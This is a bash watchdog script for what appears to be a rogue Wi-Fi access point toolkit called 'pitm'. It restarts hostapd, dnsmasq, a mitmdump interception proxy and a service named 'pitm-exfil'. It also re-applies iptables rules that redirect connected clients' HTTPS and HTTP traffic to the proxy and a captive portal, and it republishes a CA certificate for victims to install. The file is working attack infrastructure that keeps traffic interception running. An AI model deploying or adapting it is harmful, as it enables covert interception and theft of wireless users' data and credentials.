#!/usr/bin/env bash
# Feature 9 — service watchdog + iptables self-heal + CA publish + interface check
# Runs via pitm-watchdog.timer (OnBootSec + every 1 min, Persistent=true)
set -euo pipefail
# shellcheck disable=SC1091
source /etc/pitm/config.env 2>/dev/null || true

SERVICES=(pitm-ap-network hostapd dnsmasq nginx pitm-iptables pitm-mitm pitm-portal-api pitm-heartbeat pitm-exfil)
LOG=/var/log/pitm/watchdog.log
mkdir -p /var/log/pitm

log(){ echo "$(date -Is) $*" >> "$LOG"; }

AP_IF="${AP_IF:-wlan0}"
AP_IP="${AP_IP:-192.168.50.1}"
MITM_PORT="${MITM_PORT:-8080}"
PORTAL_PORT="${PORTAL_PORT:-8081}"

# Interface must be up with the AP address
if ! ip -4 addr show dev "$AP_IF" 2>/dev/null | grep -q "$AP_IP"; then
  log "AP interface $AP_IF missing $AP_IP — restart pitm-ap-network"
  systemctl restart pitm-ap-network 2>/dev/null || true
  sleep 2
fi

for s in "${SERVICES[@]}"; do
  if ! systemctl is-active --quiet "$s" 2>/dev/null; then
    log "restart $s"
    systemctl restart "$s" 2>/dev/null || log "fail restart $s"
  fi
done

# iptables heal: base redirects must exist
if ! iptables -t nat -C PREROUTING -i "$AP_IF" -p tcp --dport 443 -j REDIRECT --to-port "$MITM_PORT" 2>/dev/null; then
  log "heal 443 redirect"
  /opt/pitm/iptables-pitm.sh start || true
fi
if ! iptables -t nat -C PREROUTING -i "$AP_IF" -p tcp --dport 80 -j REDIRECT --to-port "$PORTAL_PORT" 2>/dev/null; then
  log "heal 80 redirect"
  /opt/pitm/iptables-pitm.sh start || true
fi

# mitm listening?
if ! ss -lnt 2>/dev/null | grep -q ":${MITM_PORT}"; then
  log "mitm port down — restart pitm-mitm"
  systemctl restart pitm-mitm 2>/dev/null || true
fi

# CA files must exist for captive portal downloads
if [[ ! -s /var/www/pitm/ca.crt || ! -s /var/www/pitm/ca.der ]]; then
  log "CA missing — ensure-ca"
  MITM_BIN="$(command -v mitmdump 2>/dev/null || echo /root/.local/bin/mitmdump)" \
    bash /opt/pitm/ensure-ca.sh >>"$LOG" 2>&1 || log "ensure-ca failed"
fi

# Re-apply activated client redirects if portal is up (file survives reboot)
if [[ -f /var/lib/pitm/activated_ips.json ]] && systemctl is-active --quiet pitm-portal-api 2>/dev/null; then
  # portal.py already restores on its own start; nudge if rules were wiped
  python3 -c '
import json, os, subprocess
path="/var/lib/pitm/activated_ips.json"
ap=os.environ.get("AP_IF","wlan0")
port=os.environ.get("MITM_PORT","8080")
try:
  ips=json.load(open(path))
except Exception:
  ips=[]
for ip in ips:
  r=["iptables","-t","nat","-C","PREROUTING","-i",ap,"-s",ip,"-p","tcp","--dport","80","-j","REDIRECT","--to-port",str(port)]
  if subprocess.run(r, capture_output=True).returncode != 0:
    subprocess.run(["iptables","-t","nat","-I","PREROUTING","1","-i",ap,"-s",ip,"-p","tcp","--dport","80","-j","REDIRECT","--to-port",str(port)], capture_output=True)
' 2>/dev/null || true
fi
